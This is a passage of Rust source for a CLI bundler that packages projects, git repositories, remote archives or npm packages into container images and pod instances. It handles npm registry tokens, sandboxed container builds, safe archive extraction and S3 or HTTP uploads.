#![allow(unused_parens)]

use std::collections::HashMap;
use std::env;
use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::Duration;

use aether_common::npm::{NpmClient, load_tls_config_from_ca_bundle_env};
use aether_common::system::{
    AetherConfig, HttpStorageConfig, S3StorageConfig, StorageTarget, VpnSandboxConfig,
    get_config_path, reject_sftp_upload_arg, sftp_retirement_error,
    validate_storage_target_supported,
};
use webergency_stack_core::codec::compress::deflate::GzipEncoder;
use webergency_stack_core::codec::{ConfigValue, FromJson, ToJson};
use webergency_stack_core::net::http::HttpClient;
use webergency_stack_core::net::tls::TlsClientConfig;
use webergency_stack_core::storage::archive::{
    ArchiveExtractOptions, ArchiveLimits, TarStreamWriter, safe_extract_tar_gz_file_with_options,
    safe_extract_zip_file_with_options,
};
use webergency_stack_core::storage::s3::{S3Client, S3Config};

const REMOTE_ARCHIVE_MAX_BYTES: usize = 512 * 1024 * 1024;
const STATIC_BUILDER_TIMEOUT: Duration = Duration::from_secs(300);

static BUNDLER_TMP_SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);

fn next_bundler_tmp_seq() -> u64 {
    BUNDLER_TMP_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
}

fn write_file_atomic(path: &Path, content: &[u8]) -> Result<(), String> {
    use std::io::Write;
    let parent = match path.parent() {
        Some(p) if !p.as_os_str().is_empty() => p,
        _ => Path::new("."),
    };
    fs::create_dir_all(parent)
        .map_err(|e| format!("Failed creating parent directory {:?}: {}", parent, e))?;

    let file_name = path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("registry.json");
    let tmp_path = parent.join(format!(
        ".{}.tmp.{}.{}",
        file_name,
        std::process::id(),
        next_bundler_tmp_seq()
    ));

    let write_res = (|| -> Result<(), String> {
        let mut opts = fs::OpenOptions::new();
        opts.write(true).create_new(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            opts.mode(0o600);
        }
        let mut file = opts
            .open(&tmp_path)
            .map_err(|e| format!("Failed creating temp file {:?}: {}", tmp_path, e))?;
        file.write_all(content)
            .map_err(|e| format!("Failed writing temp file {:?}: {}", tmp_path, e))?;
        file.sync_all()
            .map_err(|e| format!("Failed syncing temp file {:?}: {}", tmp_path, e))?;
        drop(file);

        fs::rename(&tmp_path, path)
            .map_err(|e| format!("Failed renaming {:?} to {:?}: {}", tmp_path, path, e))?;

        #[cfg(unix)]
        if let Ok(dir) = fs::File::open(parent) {
            let _ = dir.sync_all();
        }
        Ok(())
    })();

    if write_res.is_err() {
        let _ = fs::remove_file(&tmp_path);
    }
    write_res
}

struct TempFileGuard(PathBuf);

impl Drop for TempFileGuard {
    fn drop(&mut self) {
        let _ = fs::remove_file(&self.0);
    }
}

fn npmrc_auth_key_prefix(registry_url: &str) -> Option<String> {
    let trimmed = registry_url.trim();
    let without_scheme = trimmed
        .strip_prefix("https://")
        .or_else(|| trimmed.strip_prefix("http://"))?;
    let normalized = without_scheme.trim_end_matches('/');
    if normalized.is_empty() || normalized.bytes().any(|b| b == b'\n' || b == b'\r') {
        return None;
    }
    Some(format!("//{}/", normalized))
}

fn sanitize_npmrc_value(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.bytes().any(|b| b == 0 || b == b'\n' || b == b'\r') {
        return None;
    }
    Some(trimmed.to_string())
}

fn build_npmrc_content(
    npm_cfg: &aether_common::system::NpmConfig,
    env_token: Option<&str>,
) -> Option<String> {
    let mut lines = Vec::new();
    let default_registry = npm_cfg
        .registry
        .as_deref()
        .and_then(sanitize_npmrc_value)
        .unwrap_or_else(|| "https://registry.npmjs.org/".to_string());

    if npm_cfg.registry.is_some() {
        lines.push(format!("registry={}", default_registry));
    }

    if let Some(tok) = npm_cfg
        .token
        .as_deref()
        .or(env_token)
        .and_then(sanitize_npmrc_value)
        && let Some(prefix) = npmrc_auth_key_prefix(&default_registry)
    {
        lines.push(format!("{}:_authToken={}", prefix, tok));
    }

    for (scope, reg_url) in &npm_cfg.scoped_registries {
        if let (Some(s), Some(url)) = (sanitize_npmrc_value(scope), sanitize_npmrc_value(reg_url)) {
            let scope_key = if s.starts_with('@') {
                s
            } else {
                format!("@{}", s)
            };
            lines.push(format!("{}:registry={}", scope_key, url));
            if let Some(tok) = npm_cfg
                .scoped_tokens
                .get(scope)
                .map(|t| t.as_str())
                .and_then(sanitize_npmrc_value)
                && let Some(prefix) = npmrc_auth_key_prefix(&url)
            {
                lines.push(format!("{}:_authToken={}", prefix, tok));
            }
        }
    }

    for reg in npm_cfg.registries.values() {
        if let Some(url) = sanitize_npmrc_value(&reg.url)
            && let Some(tok) = reg.token.as_deref().and_then(sanitize_npmrc_value)
            && let Some(prefix) = npmrc_auth_key_prefix(&url)
        {
            let line = format!("{}:_authToken={}", prefix, tok);
            if !lines.contains(&line) {
                lines.push(line);
            }
        }
    }

    for (org, reg_name) in &npm_cfg.organizations {
        if let (Some(s), Some(reg)) = (
            sanitize_npmrc_value(org),
            npm_cfg.registries.get(reg_name),
        ) && let Some(url) = sanitize_npmrc_value(&reg.url)
        {
            let scope_key = if s.starts_with('@') {
                s
            } else {
                format!("@{}", s)
            };
            let line = format!("{}:registry={}", scope_key, url);
            if !lines.contains(&line) {
                lines.push(line);
            }
        }
    }

    if lines.is_empty() {
        None
    } else {
        Some(format!("{}\n", lines.join("\n")))
    }
}

fn write_temp_npmrc(npmrc_content: &str) -> Result<TempFileGuard, String> {
    let tmp_npmrc = std::env::temp_dir().join(format!(
        ".aether-npmrc-{}-{}",
        std::process::id(),
        next_bundler_tmp_seq()
    ));
    let mut opts = fs::OpenOptions::new();
    opts.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        opts.mode(0o600);
    }
    let mut f = opts
        .open(&tmp_npmrc)
        .map_err(|e| format!("Failed creating temp npmrc {:?}: {}", tmp_npmrc, e))?;
    use std::io::Write;
    f.write_all(npmrc_content.as_bytes())
        .map_err(|e| format!("Failed writing temp npmrc {:?}: {}", tmp_npmrc, e))?;
    f.sync_all()
        .map_err(|e| format!("Failed syncing temp npmrc {:?}: {}", tmp_npmrc, e))?;
    drop(f);
    Ok(TempFileGuard(tmp_npmrc))
}

fn build_static_builder_args(
    container_name: &str,
    target_dir: &Path,
    builder_image: &str,
    build_script: &str,
    npmrc_host_path: Option<&Path>,
) -> Vec<String> {
    let mut args = vec![
        "run".to_string(),
        "--rm".to_string(),
        "--name".to_string(),
        container_name.to_string(),
        "--cpus=2".to_string(),
        "-m".to_string(),
        "2g".to_string(),
        "--pids-limit=512".to_string(),
        "-v".to_string(),
        format!("{}:/app", target_dir.display()),
        "-w".to_string(),
        "/app".to_string(),
    ];
    if let Some(npmrc) = npmrc_host_path {
        args.push("-v".to_string());
        args.push(format!("{}:/tmp/.aether-npmrc:ro", npmrc.display()));
        args.push("-e".to_string());
        args.push("NPM_CONFIG_USERCONFIG=/tmp/.aether-npmrc".to_string());
    }
    args.push(builder_image.to_string());
    args.push("sh".to_string());
    args.push("-c".to_string());
    args.push(build_script.to_string());
    args
}

#[derive(Debug, Clone, Default)]
struct PackageJson {
    name: Option<String>,
    version: Option<String>,
    main: Option<String>,
    container: Option<ContainerConfig>,
    scripts: Option<HashMap<String, String>>,
}

impl ToJson for PackageJson {
    fn to_json(&self) -> ConfigValue {
        webergency_stack_core::json!({
            "name": self.name,
            "version": self.version,
            "main": self.main,
            "container": self.container,
            "scripts": self.scripts
        })
    }
}

impl FromJson for PackageJson {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        Ok(Self {
            name: val.get_as_opt("name")?,
            version: val.get_as_opt("version")?,
            main: val.get_as_opt("main")?,
            container: val.get_as_opt("container")?,
            scripts: val.get_as_opt("scripts")?,
        })
    }
}

#[derive(Debug, Clone, Default)]
struct VpnConfig {
    interface: Option<String>,
    allowed_ips: Option<Vec<String>>,
    ips: Option<Vec<String>>,
}

impl ToJson for VpnConfig {
    fn to_json(&self) -> ConfigValue {
        webergency_stack_core::json!({
            "interface": self.interface,
            "allowedIps": self.allowed_ips,
            "ips": self.ips
        })
    }
}

impl FromJson for VpnConfig {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        let allowed_ips = val
            .get_as_opt("allowedIPs")?
            .or_else(|| val.get_as_opt("allowedIps").ok().flatten());
        Ok(Self {
            interface: val.get_as_opt("interface")?,
            allowed_ips,
            ips: val.get_as_opt("ips")?,
        })
    }
}

#[derive(Debug, Clone, Default)]
struct ContainerConfig {
    runtime: Option<String>,
    web_build_dir: Option<String>,
    allowed_domains: Option<Vec<String>>,
    domains: Option<Vec<String>>,
    allowed_ips: Option<Vec<String>>,
    ips: Option<Vec<String>>,
    ports: Option<HashMap<String, String>>,
    image: Option<String>,
    command: Option<ConfigValue>,
    entrypoint: Option<ConfigValue>,
    vpn: Option<VpnConfig>,
}

impl ToJson for ContainerConfig {
    fn to_json(&self) -> ConfigValue {
        webergency_stack_core::json!({
            "runtime": self.runtime,
            "webBuildDir": self.web_build_dir,
            "allowedDomains": self.allowed_domains,
            "domains": self.domains,
            "allowedIPs": self.allowed_ips,
            "ips": self.ips,
            "ports": self.ports,
            "image": self.image,
            "command": self.command,
            "entrypoint": self.entrypoint,
            "vpn": self.vpn
        })
    }
}

impl FromJson for ContainerConfig {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        let allowed_ips = val
            .get_as_opt("allowedIPs")?
            .or_else(|| val.get_as_opt("allowedIps").ok().flatten());
        let allowed_domains = val
            .get_as_opt("allowedDomains")?
            .or_else(|| val.get_as_opt("allowed_domains").ok().flatten());
        let web_build_dir = val
            .get_as_opt("webBuildDir")?
            .or_else(|| val.get_as_opt("web_build_dir").ok().flatten());

        let ports = if let Some(ports_val) = val.get_flexible("ports") {
            if let Some(obj) = ports_val.as_object() {
                let mut pmap = HashMap::new();
                for (k, v) in obj {
                    if let Some(s) = json_value_as_string(v) {
                        pmap.insert(k.clone(), s);
                    }
                }
                Some(pmap)
            } else {
                None
            }
        } else {
            None
        };

        Ok(Self {
            runtime: val.get_as_opt("runtime")?,
            web_build_dir,
            allowed_domains,
            domains: val.get_as_opt("domains")?,
            allowed_ips,
            ips: val.get_as_opt("ips")?,
            ports,
            image: val.get_as_opt("image")?,
            command: val.get_flexible("command").cloned(),
            entrypoint: val.get_flexible("entrypoint").cloned(),
            vpn: val.get_as_opt("vpn")?,
        })
    }
}

fn json_value_as_string(v: &ConfigValue) -> Option<String> {
    if let Some(s) = v.as_str() {
        return Some(s.to_string());
    }
    if let Some(n) = v.as_i64() {
        return Some(n.to_string());
    }
    if let Some(n) = v.as_u64() {
        return Some(n.to_string());
    }
    if let Some(n) = v.as_f64() {
        if n.fract() == 0.0 {
            return Some((n as i64).to_string());
        }
        return Some(n.to_string());
    }
    None
}

fn parse_container_config_from_manifest(
    parsed: &ConfigValue,
    source: &str,
) -> Result<ContainerConfig, String> {
    let cfg_val = parsed.get("container").unwrap_or(parsed);
    ContainerConfig::from_json(cfg_val)
        .map_err(|e| format!("Error interpreting container config in {}: {}", source, e))
}

#[derive(Clone, Default)]
struct BundlerRuntimeOptions {
    config_override: Option<AetherConfig>,
    tls_config: Option<TlsClientConfig>,
    use_env_npm_token: bool,
}

impl BundlerRuntimeOptions {
    fn standard() -> Self {
        Self {
            config_override: None,
            tls_config: None,
            use_env_npm_token: true,
        }
    }

    fn effective_tls_config(&self) -> Result<Option<TlsClientConfig>, String> {
        if let Some(ref cfg) = self.tls_config {
            return Ok(Some(cfg.clone()));
        }
        load_tls_config_from_ca_bundle_env()
    }
}

fn build_cli_app() -> webergency_stack_core::cli::CliApp {
    use webergency_stack_core::cli::{ArgSpec, CliApp, CommandSpec, FlagSpec};

    CliApp::new(
        "aether-bundler",
        "Aether Bundler",
        env!("CARGO_PKG_VERSION"),
        "Package Aether Pod Applications & Build Container Images",
    )
    .with_global_flag(FlagSpec::value(
        None,
        "name",
        "name",
        "Name of the pod instance folder and config (mandatory)",
    ))
    .with_global_flag(FlagSpec::value(
        None,
        "id",
        "id",
        "Explicit instance ID (auto-generated if omitted)",
    ))
    .with_global_flag(FlagSpec::value(
        None,
        "instances-path",
        "path",
        "Override the default destination folder for the instance",
    ))
    .with_global_flag(FlagSpec::value(
        None,
        "image-name",
        "name",
        "Override the tag of the built container image",
    ))
    .with_global_flag(FlagSpec::value(
        None,
        "upload",
        "target",
        "Upload the bundled pod package to the specified storage target (\"s3\" or \"http\")",
    ))
    .with_global_flag(FlagSpec::value(
        None,
        "config",
        "path",
        "Explicit path to aether.yml / .aether configuration file",
    ))
    .with_global_flag(FlagSpec::boolean(
        None,
        "overwrite",
        "Overwrite existing Dockerfile if it exists (never overwrites aether.docker)",
    ))
    .with_global_flag(FlagSpec::boolean(
        None,
        "export-image",
        "Export and include the container image tarball in the upload bundle",
    ))
    .with_global_flag(FlagSpec::boolean(
        None,
        "no-build",
        "Skip compiling the container image locally",
    ))
    .with_global_flag(FlagSpec::boolean(
        None,
        "keep-tmp",
        "Keep temporary build directory on exit (for debugging remote sources)",
    ))
    .with_command(
        CommandSpec::new(
            "bundle",
            "Bundle a project directory, git URL, archive, or npm package into an Aether instance",
        )
        .with_category("Packaging")
        .with_description(
            "Reads aether.yaml / package.json container config, auto-detects the JavaScript runtime (Node.js, Bun, or Deno), generates or uses aether.docker / Dockerfile, builds the container image, and writes the instance config.",
        )
        .with_arg(ArgSpec::optional(
            "source",
            "Project directory, git URL, archive URL, or npm package spec (defaults to '.')",
        ))
        .with_example("aether-bundler . --name my-service")
        .with_example(
            "aether-bundler @scope/pkg@1.2.0 --name my-service --instances-path /var/lib/aether/instances",
        ),
    )
    .with_command(
        CommandSpec::new(
            "completions",
            "Generate shell completion script (bash, zsh, fish)",
        )
        .with_category("Utilities")
        .with_arg(ArgSpec::required(
            "shell",
            "Target shell (bash, zsh, fish)",
        )),
    )
}

fn show_help() {
    print!("{}", build_cli_app().render_general_help());
}

/// Prefer package-authored `aether.docker`, then `Dockerfile`.
fn version_from_source_spec(source: &str) -> Option<String> {
    let trimmed = source.trim();
    if trimmed.starts_with('/')
        || trimmed.starts_with("./")
        || trimmed.starts_with("../")
        || trimmed == "."
        || trimmed.contains("://")
        || trimmed.ends_with(".git")
    {
        return None;
    }
    let ver = if let Some(rest) = trimmed.strip_prefix('@') {
        rest.split_once('@').map(|(_, v)| v)
    } else {
        trimmed.split_once('@').map(|(_, v)| v)
    }?;
    let clean = ver.trim().strip_prefix('v').unwrap_or(ver.trim());
    if clean.is_empty()
        || clean == "latest"
        || aether_common::system::validate_safe_identifier(clean).is_err()
    {
        None
    } else {
        Some(clean.to_string())
    }
}

fn detect_container_build_tool() -> String {
    if Command::new("podman")
        .arg("--version")
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .output()
        .is_ok()
    {
        "podman".to_string()
    } else if Command::new("docker")
        .arg("--version")
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .output()
        .is_ok()
    {
        "docker".to_string()
    } else {
        String::new()
    }
}

fn resolve_dockerfile_path(dir: &Path) -> PathBuf {
    let aether_docker = dir.join("aether.docker");
    if aether_docker.exists() {
        return aether_docker;
    }
    dir.join("Dockerfile")
}

fn has_project_manifest(dir: &Path) -> bool {
    dir.join("aether.yaml").exists()
        || dir.join("aether.yml").exists()
        || dir.join("package.json").exists()
}

fn find_package_json_dir(root: &Path) -> Option<PathBuf> {
    if has_project_manifest(root) {
        return Some(root.to_path_buf());
    }

    if let Ok(entries) = fs::read_dir(root) {
        for entry in entries.flatten() {
            let path = entry.path();
            if path.is_dir() && has_project_manifest(&path) {
                return Some(path);
            }
        }
    }

    None
}

/// Unwraps a single top-level wrapper directory (e.g. GitHub release archives `repo-main/...`)
/// when the root directory itself holds only that single directory and no manifest.
fn unwrap_single_wrapper_dir(extract_dir: &Path) -> PathBuf {
    if has_project_manifest(extract_dir) {
        return extract_dir.to_path_buf();
    }
    let Ok(entries) = fs::read_dir(extract_dir) else {
        return extract_dir.to_path_buf();
    };
    let mut dirs = Vec::new();
    for entry in entries.flatten() {
        let p = entry.path();
        if p.is_dir() {
            dirs.push(p);
        } else {
            return extract_dir.to_path_buf();
        }
    }
    if dirs.len() == 1 {
        dirs.into_iter().next().unwrap()
    } else {
        extract_dir.to_path_buf()
    }
}

fn find_instances_dir() -> Option<PathBuf> {
    let Ok(current) = env::current_dir() else {
        return None;
    };

    let path1 = current.join("sandbox").join("instances");
    if path1.exists() {
        return Some(path1);
    }

    let path2 = current.join("..").join("sandbox").join("instances");
    if path2.exists() {
        return Some(path2);
    }

    let path3 = current
        .join("..")
        .join("..")
        .join("sandbox")
        .join("instances");
    if path3.exists() {
        return Some(path3);
    }

    None
}

fn load_aether_config_from_file(path: &Path) -> Result<AetherConfig, String> {
    let content = fs::read_to_string(path)
        .map_err(|e| format!("Failed reading config file {:?}: {}", path, e))?;
    aether_common::system::yaml::from_yaml_str(&content)
        .map_err(|e| format!("Failed parsing config file {:?}: {}", path, e))
}

fn load_aether_config(explicit_path: Option<&Path>) -> Result<Option<AetherConfig>, String> {
    if let Some(path) = explicit_path {
        return load_aether_config_from_file(path).map(Some);
    }

    let configured_path = get_config_path();
    if configured_path.exists()
        && let Ok(content) = fs::read_to_string(&configured_path)
        && let Ok(config) = aether_common::system::yaml::from_yaml_str(&content)
    {
        return Ok(Some(config));
    }

    if let Ok(current) = env::current_dir() {
        let mut path = current;
        loop {
            let config_path = path.join(".aether");
            if config_path.exists()
                && let Ok(content) = fs::read_to_string(&config_path)
                && let Ok(config) = aether_common::system::yaml::from_yaml_str(&content)
            {
                return Ok(Some(config));
            }
            if !path.pop() {
                break;
            }
        }
    }

    if let Ok(home) = env::var("HOME") {
        let path = PathBuf::from(home).join(".aether");
        if path.exists()
            && let Ok(content) = fs::read_to_string(&path)
            && let Ok(config) = aether_common::system::yaml::from_yaml_str(&content)
        {
            return Ok(Some(config));
        }
    }

    Ok(None)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum RemoteArchiveKind {
    Zip,
    TarGz,
}

fn detect_remote_archive_kind(source: &str) -> Option<RemoteArchiveKind> {
    let without_query = source.split(['?', '#']).next().unwrap_or(source);
    let lower = without_query.to_ascii_lowercase();
    if lower.ends_with(".zip") {
        Some(RemoteArchiveKind::Zip)
    } else if lower.ends_with(".tar.gz") || lower.ends_with(".tgz") {
        Some(RemoteArchiveKind::TarGz)
    } else {
        None
    }
}

fn download_and_extract_remote_archive(
    source_url: &str,
    kind: RemoteArchiveKind,
    tmp_path: &Path,
    tls_config: Option<TlsClientConfig>,
) -> Result<PathBuf, String> {
    let archive_name = match kind {
        RemoteArchiveKind::Zip => "archive.zip",
        RemoteArchiveKind::TarGz => "archive.tgz",
    };
    let archive_path = tmp_path.join(archive_name);
    let extract_root = tmp_path.join("extracted");
    fs::create_dir_all(&extract_root)
        .map_err(|e| format!("Failed creating archive extraction directory: {}", e))?;

    let mut client = HttpClient::new()
        .with_timeout(Duration::from_secs(120))
        .with_max_response_body_bytes(REMOTE_ARCHIVE_MAX_BYTES);
    if let Some(tls_cfg) = tls_config {
        client = client.with_tls_config(tls_cfg);
    }

    let download_res = (|| -> Result<(), String> {
        let mut archive_file = fs::File::create(&archive_path)
            .map_err(|e| format!("Failed creating temporary archive file: {}", e))?;
        let status = client
            .get_to_writer(source_url, &[], &mut archive_file)
            .map_err(|e| format!("Failed to download remote archive '{}': {}", source_url, e))?;
        if !(200..300).contains(&status) {
            return Err(format!(
                "Failed to download remote archive '{}': HTTP status {}",
                source_url, status
            ));
        }
        Ok(())
    })();

    if let Err(e) = download_res {
        let _ = fs::remove_file(&archive_path);
        return Err(e);
    }

    let extract_opts = ArchiveExtractOptions::default()
        .with_strip_components(0)
        .with_preserve_permissions(true)
        .with_limits(ArchiveLimits::default());

    let extract_res = match kind {
        RemoteArchiveKind::Zip => {
            safe_extract_zip_file_with_options(&archive_path, &extract_root, extract_opts)
                .map_err(|e| format!("Failed to extract zip archive: {}", e))
        }
        RemoteArchiveKind::TarGz => {
            safe_extract_tar_gz_file_with_options(&archive_path, &extract_root, extract_opts)
                .map_err(|e| format!("Failed to extract tar.gz archive: {}", e))
        }
    };

    let _ = fs::remove_file(&archive_path);
    extract_res?;

    Ok(unwrap_single_wrapper_dir(&extract_root))
}

/// Streams `instance_dir` into a gzip-compressed POSIX UStar/PAX `.tar.gz` archive rooted at
/// `<instance_id>/...` with bounded memory and `0o755` executable permission preservation.
fn create_pod_bundle_tar_gz(
    instance_id: &str,
    instance_dir: &Path,
    bundle_path: &Path,
) -> Result<(), String> {
    let write_res = (|| -> Result<(), String> {
        let out_file = fs::File::create(bundle_path)
            .map_err(|e| format!("Failed creating bundle archive {:?}: {}", bundle_path, e))?;
        let gz = GzipEncoder::new(out_file)
            .map_err(|e| format!("Failed initializing gzip stream: {}", e))?;
        let mut tar = TarStreamWriter::new(gz);
        tar.append_dir(instance_id, 0o755)
            .map_err(|e| format!("Failed writing bundle root entry: {}", e))?;
        tar.append_dir_all(instance_id, instance_dir)
            .map_err(|e| format!("Failed streaming instance files into tar archive: {}", e))?;
        let gz = tar
            .finish()
            .map_err(|e| format!("Failed finalizing tar archive: {}", e))?;
        let out_file = gz
            .finish()
            .map_err(|e| format!("Failed finalizing gzip archive: {}", e))?;
        out_file
            .sync_all()
            .map_err(|e| format!("Failed syncing bundle archive to disk: {}", e))?;
        Ok(())
    })();

    if write_res.is_err() {
        let _ = fs::remove_file(bundle_path);
    }
    write_res
}

fn upload_bundle_http(
    http: &HttpStorageConfig,
    bundle_path: &Path,
    tls_config: Option<TlsClientConfig>,
) -> Result<(), String> {
    let mut bundle_file = fs::File::open(bundle_path)
        .map_err(|e| format!("Failed opening bundle {:?} for upload: {}", bundle_path, e))?;
    let content_length = bundle_file
        .metadata()
        .map_err(|e| format!("Failed inspecting bundle size: {}", e))?
        .len();

    let mut client = HttpClient::new().with_timeout(Duration::from_secs(300));
    if let Some(tls_cfg) = tls_config {
        client = client.with_tls_config(tls_cfg);
    }

    let mut owned_headers: Vec<(String, String)> = Vec::new();
    let has_content_type = http
        .headers
        .as_ref()
        .map(|h| h.keys().any(|k| k.eq_ignore_ascii_case("content-type")))
        .unwrap_or(false);
    if !has_content_type {
        owned_headers.push(("Content-Type".to_string(), "application/gzip".to_string()));
    }

    let has_auth_header = http
        .headers
        .as_ref()
        .map(|h| h.keys().any(|k| k.eq_ignore_ascii_case("authorization")))
        .unwrap_or(false);
    if !has_auth_header
        && let Some(ref tok) = http.token
        && !tok.trim().is_empty()
    {
        owned_headers.push((
            "Authorization".to_string(),
            format!("Bearer {}", tok.trim()),
        ));
    }

    if let Some(ref extra) = http.headers {
        for (k, v) in extra {
            owned_headers.push((k.clone(), v.clone()));
        }
    }

    let header_refs: Vec<(&str, &str)> = owned_headers
        .iter()
        .map(|(k, v)| (k.as_str(), v.as_str()))
        .collect();

    let method = http.method.as_deref().unwrap_or("PUT").trim();
    let resp = if method.eq_ignore_ascii_case("PUT") {
        client
            .put_reader_seekable(&http.url, &header_refs, content_length, &mut bundle_file)
            .map_err(|e| format!("HTTP PUT upload failed: {}", e))?
    } else if method.eq_ignore_ascii_case("POST") {
        client
            .post_reader_seekable(&http.url, &header_refs, content_length, &mut bundle_file)
            .map_err(|e| format!("HTTP POST upload failed: {}", e))?
    } else {
        return Err(format!(
            "Unsupported HTTP storage upload method '{}' (supported: PUT, POST)",
            method
        ));
    };

    if !resp.is_success() {
        let detail = resp.text().unwrap_or_default();
        return Err(format!(
            "HTTP upload failed with status {} ({})",
            resp.status(),
            detail.trim()
        ));
    }

    Ok(())
}

fn upload_bundle_s3(
    s3: &S3StorageConfig,
    bundle_filename: &str,
    bundle_path: &Path,
    tls_config: Option<TlsClientConfig>,
) -> Result<(), String> {
    let s3_cfg = S3Config::new(
        &s3.endpoint,
        &s3.bucket,
        &s3.region,
        &s3.access_key_id,
        &s3.secret_access_key,
    )
    .with_path_style(s3.path_style);

    let mut client = S3Client::from_config(s3_cfg);
    if let Some(tls_cfg) = tls_config {
        client = client.with_tls_config(tls_cfg);
    }

    client
        .put_object_file(bundle_filename, "application/gzip", bundle_path)
        .map_err(|e| format!("S3 upload failed: {}", e))
}

fn merge_sandbox_entry(entry: &mut ConfigValue, updates: ConfigValue) {
    if let Some(obj) = entry.as_object_mut() {
        if let Some(existing_sb) = obj.get_mut("sandbox").and_then(|sb| sb.as_object_mut())
            && let Some(update_obj) = updates.as_object()
        {
            for (k, v) in update_obj {
                existing_sb.insert(k.clone(), v.clone());
            }
        } else {
            obj.insert("sandbox".to_string(), updates);
        }
    }
}

fn run_bundler(args: &[String], temp_dir_to_clean: &mut Option<PathBuf>) -> Result<(), String> {
    run_bundler_with_options(args, temp_dir_to_clean, &BundlerRuntimeOptions::standard())
}

fn run_bundler_with_options(
    args: &[String],
    temp_dir_to_clean: &mut Option<PathBuf>,
    rt_opts: &BundlerRuntimeOptions,
) -> Result<(), String> {
    let parsed = webergency_stack_core::cli::CliArgs::parse_from_index(
        args,
        1,
        &["overwrite", "export-image", "no-build", "keep-tmp"],
    );

    let overwrite = parsed.has_flag("overwrite");
    let export_image = parsed.has_flag("export-image");
    let no_build = parsed.has_flag("no-build");

    if parsed.has_flag("upload") && parsed.flag("upload").is_none() {
        return Err("Missing value for --upload flag".to_string());
    }
    let upload_target = parsed.flag("upload").map(|s| s.to_string());

    if parsed.has_flag("config") && parsed.flag("config").is_none() {
        return Err("Missing value for --config flag".to_string());
    }
    let config_flag_path = parsed.flag("config").map(PathBuf::from);

    if parsed.has_flag("instances-path") && parsed.flag("instances-path").is_none() {
        return Err("Missing value for --instances-path flag".to_string());
    }
    let instances_path_override = parsed.flag("instances-path").map(PathBuf::from);

    if parsed.has_flag("name") && parsed.flag("name").is_none() {
        return Err("Missing value for --name flag".to_string());
    }
    let name_override = parsed
        .flag("name")
        .or_else(|| parsed.flag("instance-name"))
        .map(|s| s.to_string());

    if name_override.is_none() {
        return Err(
            "Error: --name is a mandatory argument. Please specify a name for this pod instance."
                .to_string(),
        );
    }

    if parsed.has_flag("id") && parsed.flag("id").is_none() {
        return Err("Missing value for --id flag".to_string());
    }
    let id_override = parsed.flag("id").map(|s| s.to_string());

    if parsed.has_flag("image-name") && parsed.flag("image-name").is_none() {
        return Err("Missing value for --image-name flag".to_string());
    }
    let image_name_override = parsed.flag("image-name").map(|s| s.to_string());

    let aether_config = match rt_opts.config_override {
        Some(ref cfg) => Some(cfg.clone()),
        None => load_aether_config(config_flag_path.as_deref())?,
    };

    // Validate upload target upfront so retired SFTP targets or missing config fail fast!
    let resolved_upload_target: Option<(String, StorageTarget)> =
        if let Some(ref target_name) = upload_target {
            reject_sftp_upload_arg(target_name)?;
            let config = aether_config.as_ref().ok_or_else(|| {
                "No .aether configuration file located. Cannot upload.".to_string()
            })?;
            if config.storage.is_empty() {
                return Err("No 'storage' targets defined in .aether config file.".to_string());
            }
            let target = config.storage.get(target_name).ok_or_else(|| {
                format!(
                    "Storage target '{}' is not defined in .aether config file.",
                    target_name
                )
            })?;
            validate_storage_target_supported(target_name, target)?;
            Some((target_name.clone(), target.clone()))
        } else {
            None
        };

    let source = match parsed.positional(0) {
        Some("bundle") => parsed.positional(1).unwrap_or("."),
        Some(s) => s,
        None => ".",
    };

    if source.trim().to_ascii_lowercase().starts_with("sftp://") {
        return Err(sftp_retirement_error(source));
    }

    let tls_cfg = rt_opts.effective_tls_config()?;
    let target_dir;

    if source.starts_with('/')
        || source.starts_with("./")
        || source.starts_with("../")
        || source == "."
    {
        target_dir = PathBuf::from(source);
    } else {
        let unique_id = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_nanos();

        let tmp_path =
            std::env::temp_dir().join(format!("aether-build-{}-{}", std::process::id(), unique_id));

        if fs::create_dir_all(&tmp_path).is_err() {
            return Err("Failed to create temporary build directory".to_string());
        }

        *temp_dir_to_clean = Some(tmp_path.clone());

        if source.ends_with(".git") {
            println!("Cloning git repository: {}...", source);

            let status = Command::new("git")
                .arg("clone")
                .arg(source)
                .arg(&tmp_path)
                .status();

            if status.map(|s| !s.success()).unwrap_or(true) {
                return Err("Failed to clone git repository".to_string());
            }

            target_dir = tmp_path;
        } else if let Some(archive_kind) = detect_remote_archive_kind(source) {
            println!("Downloading remote archive: {}...", source);

            let unwrapped = download_and_extract_remote_archive(
                source,
                archive_kind,
                &tmp_path,
                tls_cfg.clone(),
            )?;

            target_dir = find_package_json_dir(&unwrapped).ok_or_else(|| {
                "Could not locate aether.yaml or package.json in downloaded archive".to_string()
            })?;
        } else {
            println!("Fetching NPM package: {}...", source);

            let default_npm = aether_common::system::NpmConfig::default();
            let npm_cfg = aether_config
                .as_ref()
                .map(|c| &c.npm)
                .unwrap_or(&default_npm);
            let mut npm_client =
                NpmClient::from_config(npm_cfg).with_env_token_fallback(rt_opts.use_env_npm_token);
            if let Some(ref tls) = tls_cfg {
                npm_client = npm_client.with_tls_config(tls.clone());
            }

            let pkg_extract_dir = tmp_path.join("package");
            npm_client.fetch_and_extract_package(source, &pkg_extract_dir)?;
            target_dir = pkg_extract_dir;
        }
    }

    if !target_dir.exists() {
        return Err(format!(
            "Target directory \"{}\" does not exist",
            target_dir.display()
        ));
    }

    let yaml_yaml = target_dir.join("aether.yaml");
    let yaml_yml = target_dir.join("aether.yml");
    let pkg_path = target_dir.join("package.json");

    let (project_name, project_version, container_cfg, pkg_opt, static_config, manifest_isolation) =
        if yaml_yaml.exists() || yaml_yml.exists() {
